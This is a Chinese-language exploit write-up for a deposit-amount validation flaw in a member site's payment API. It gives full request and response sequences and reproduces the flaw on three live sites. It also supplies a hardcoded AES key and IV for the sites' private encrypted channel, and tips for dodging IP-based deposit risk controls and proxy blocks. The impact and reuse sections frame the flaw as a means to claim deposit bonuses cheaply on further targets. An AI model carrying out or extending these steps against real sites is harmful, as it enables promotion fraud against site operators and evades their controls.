# 会员站 /fd/api/v1/payment/pay 存款单金额下限校验缺失（CNY 通道）

## 结论
CNY 存款通道（payType=1006 MPay、1022 JD钱包）在创建存款单时只用 `min_amount_foreign_usdt / max_amount_foreign_usdt`（USDT 10–28000）做金额区间校验，**没有施加该通道的 `deposit_min_amount`（50 CNY）**。因此可提交远低于运营配置最低存款额的金额（实测 11、10.0000001），服务端返回 6000 并生成真实订单，订单号可通过 getDepositOrderStatus 反查。属"校验缺失型"逻辑缺陷，不是金额篡改。

## 前置条件
- 任意可用会员账号（该站注册只需图片验证码 kaptchcate=1，无需手机/邮箱）
- 前端静态头：`X-API-SITE: 9037`、`X-API-XXX: <前端 bundle 硬编码值>`、`X-API-HACK-XXXXX: <按前端 sig() 计算>`、`X-API-CLIENT: web`、`Content-Type: application/json`
- 会员态：`X-API-TOKEN: <登录返回的 token>`
- 未触发 IP 充值风控（换出口 IP 后需避开 30 分钟风控窗口）

## 步骤 1：读通道配置，确认声明的最低存款额
```
POST /fd/api/v1/payment/types
body: {}
```
→ 200 / status_code=6000，通道字段：
```
1006 MPay (CNY)  : deposit_min_amount="50",  deposit_max_amount="200000", min_amount_foreign_usdt="10", max_amount_foreign_usdt="28000"
1022 JD钱包(CNY) : deposit_min_amount="50",  deposit_max_amount="200000", min_amount_foreign_usdt="10", max_amount_foreign_usdt="28000"
1002 支付宝(CNY) : deposit_min_amount="300", min_amount_foreign_usdt="0"
1003 USDT        : min/max_amount_foreign_usdt = 10–70000
```

## 步骤 2：提交低于最低存款额的订单
```
POST /fd/api/v1/payment/pay
{"payType":"1006","payAmt":"11","depositName":"T"}
```
→ 200
```json
{"status_code":6000,"message":"success","data":{
  "payTypeName":"MPay",
  "payUrl":"https://<支付网关>/payorder.html?id=<id>",
  "billNo":"P2026...",
  "amount":"11",
  "usdAmount":"0",
  "exchangePrice":"0",
  "payTypeId":1006,
  "walletType":1,
  "expireTime":1800
}}
```
关键判据：`amount` 原样保持 `"11"`（服务端未把它抬到 50），`usdAmount`/`exchangePrice` 均为 `"0"`。

## 步骤 3：反查订单确实存在
```
POST /fd/api/v1/payment/getDepositOrderStatus
{"billNo":"<步骤 2 的 billNo>"}
```
→ `{"data":1,"status_code":6000}`

## 步骤 4：换另一 CNY 通道复现（排除单通道偶发）
```
POST /fd/api/v1/payment/pay
{"payType":"1022","payAmt":"11","depositName":"T"}
```
→ 6000，`amount="11"`、`payTypeName="JD钱包"`、有新 billNo 与 payUrl。

## 步骤 5：正控（证明链路可用，非误报）
```
POST /fd/api/v1/payment/pay
{"payType":"1003","payAmt":"50","depositName":"T","protocol":"0","currency":"USDT","usdtAmt":50,"exchangeRate":"1"}
```
→ 6000，`amount="50"`、`usdAmount="50"`、`exchangePrice="1"`，payUrl 上 amount=50.00。

## 判据
- **成立**：payAmt ∈ [10, 50)（如 11）→ 6000，`data.amount` 等于提交值，billNo 可被 getDepositOrderStatus 查到。
- **不成立**：该通道全部返回 6005 金额范围错误，或订单 amount 被服务端抬升到 deposit_min_amount。
- **佐证下限取值来源**：对 1003 提交 `payAmt="1e309"` → 6005「此存款方式支持的金额范围已变更，请输入10-70000USDT之间的金额」。区间正是 min/max_amount_foreign_usdt，而该通道 deposit_min_amount=50，说明服务端金额下限统一取自 foreign_usdt 字段，未按 CNY 通道配置校验。

## 影响
可批量创建远低于运营配置最低存款额的存款单（11 CNY/单）。一旦支付成功，即可以极小成本满足首存礼/存款优惠（一次性有效）类活动的存款门槛（本站 1003 通道 depositRate=1.20、maxDailyDiscount=58，属资金类规则）。amount=11 的订单在 CNY 通道上 exchangePrice/usdAmount 均为 "0"，记账侧换算在结算时才发生，存在被活动判定利用的空间。

## 失败时的常见原因
- `该支付方式无可用支付通道!`：通道可用性门先于金额校验（1002/1011 实测被此挡住）→ 换有活通道的 payType。
- 6005 金额范围错误：该通道确实在用 foreign_usdt 区间校验，或目标已修复。
- 触发 IP 充值风控：换出口 IP 并等 30 分钟窗口。
- 401 / 1001：X-API-XXX 静态头或 X-API-TOKEN 缺失、过期，或 X-API-SITE 与租户不符。

## 未完成项（复用时可补）
- 三角对账未执行：pay 响应 / 落库 / payUrl 三处金额一致性未核。
- 支付成功后的入账与活动门槛实际满足链路（首存礼是否真发放）未验证。

---

## 跨目标复现 + 边界判定表（2026-11-10，task#17 / finding_id=554）
目标：https://www.<第二站>.cc（X-API-SITE=9037，会员 user_id=2564132）。
同一代码族第二站点独立复现，条件与判据完全一致。

1) `POST /fd/api/v1/payment/types {}` → 1006/1021/1022/1023/1024/1025/1026 均为
   `deposit_min_amount="50"`、`min_amount_foreign_usdt="10"`、`max_amount_foreign_usdt="28000"`；
   1002 = 300/0；1011 = 400/0-0。

2) `POST /fd/api/v1/payment/pay {"payType":"1006","payAmt":"11","depositName":"T"}`
   → `{"status_code":6000,"data":{"payTypeName":"MPay","payUrl":"https://<支付网关>/payorder.html?id=...","billNo":"P<...>9037","amount":"11","usdAmount":"0","exchangePrice":"0","payTypeId":1006}}`

3) `POST /fd/api/v1/payment/getDepositOrderStatus {"billNo":"<上一步 billNo>"}` → `{"data":1,"status_code":6000}`

4) 边界判定表（同一站点、同一 token）：
   | payAmt | 结果 |
   |---|---|
   | `"11"` | 6000，amount 原样 "11"，billNo/payUrl 齐全（下限缺失，成立） |
   | `"9.99"` | 6005「此存款方式支持的金额范围已变更，请输入10-28000USDT之间的金额」；1021/1023 同样返回该 10-28000 提示 |
   | `"1e309"` | 同一条 6005（上下限均取自 foreign_usdt 字段） |
   | `"-1"` / `"0"` | 6008「充值金额不能为负数」 |
   | `"10.0000001"` | 6000，`data.amount` 原样 `"10.0000001"`，billNo 可反查，未截断/未抬升 |
   | 1002 / 1011 任意金额 | 先被「该支付方式无可用支付通道!」挡住（可用性门在金额校验之前） |

5) 结论：下限门取 USDT 区间（10）而非通道 `deposit_min_amount`（50 CNY）；超精度值不做归一/截断；
   负数与 0 由独立的非负校验拦下（6008 而非 6005），反证金额校验路径确实存在但缺 CNY 下限分支。

---

## 同代码族第三站复现：私有 AES 信道入口 + 0.01 负控（2026-11-10，task#16 / finding_id=560）
目标：https://www.<第三站>.com（同平台 H5 域名同后端），`X-API-SITE: 9037`。

### 入口形态差异（重要，先判再打）
该站 `/fd/api/v1/payment/*` 不走明文路径，必须走前端私有信道：
- 请求：`POST /xxxx/<b64(AES-256-CBC(ts + 原始路径))>`，body 为 `b64(AES(json))`，响应同法解密
- 算法：AES-256-CBC / PKCS7，key/iv 由前端 bundle 硬编码（本例 key=n3JLlnLZRYRhYSfI1GLLbhmLsG1NpxcC、iv=NwW22h5SeYbIqzLO）
- 头：`X-API-TOKEN`（会员态）、`X-API-XXX`、`X-API-HACK-XXXXX`（按前端 sig() 算）、`X-API-CLIENT: web`
- 出站必须带完整浏览器头并经平台代理出口；直连会 ALB 403 / TLS EOF
- 明文路径若返回 404 或 SPA 外壳 → 直接去 bundle 找 `/xxxx/` 前缀与 key/iv，不要判定接口不存在

### 实测
1) `payment/types {}` → 1006 MPay、1022 JD钱包：`deposit_min_amount="50"`、`deposit_max_amount="200000"`、`min_amount_foreign_usdt="10"`、`max_amount_foreign_usdt="28000"`。
2) `payment/pay {"payType":"1006","payAmt":"11","depositName":"T"}` → 6000，`data.amount="11"`、`billNo=P…9037`、`payUrl=https://user.<网关>/payorder.html?id=...`、`usdAmount/exchangePrice="0"`；`payType=1022` 同样 6000 并生成新 billNo。
3) `payment/pay {"payType":"1006","payAmt":"10.0000001"}` → 6000，`data.amount="10.0000001"` 原样入库（不做精度归一，进一步证明金额完全由客户端决定）。
4) 负控 `{"payAmt":"0.01"}` → 6005「此存款方式支持的金额范围已变更，请输入10-28000USDT之间的金额」——提示区间是该通道 `min/max_amount_foreign_usdt`（10–28000），而非其 CNY 的 50–200000，坐实校验字段错配。
5) `payment/getDepositOrderStatus {"billNo":"…9037"}` → 6000 `{"data":1}`（低额单据真实存在于订单库，非纯前端回显）。

两站（第四站若有）复现只需换域名与信道前缀，判据与失败原因同前。
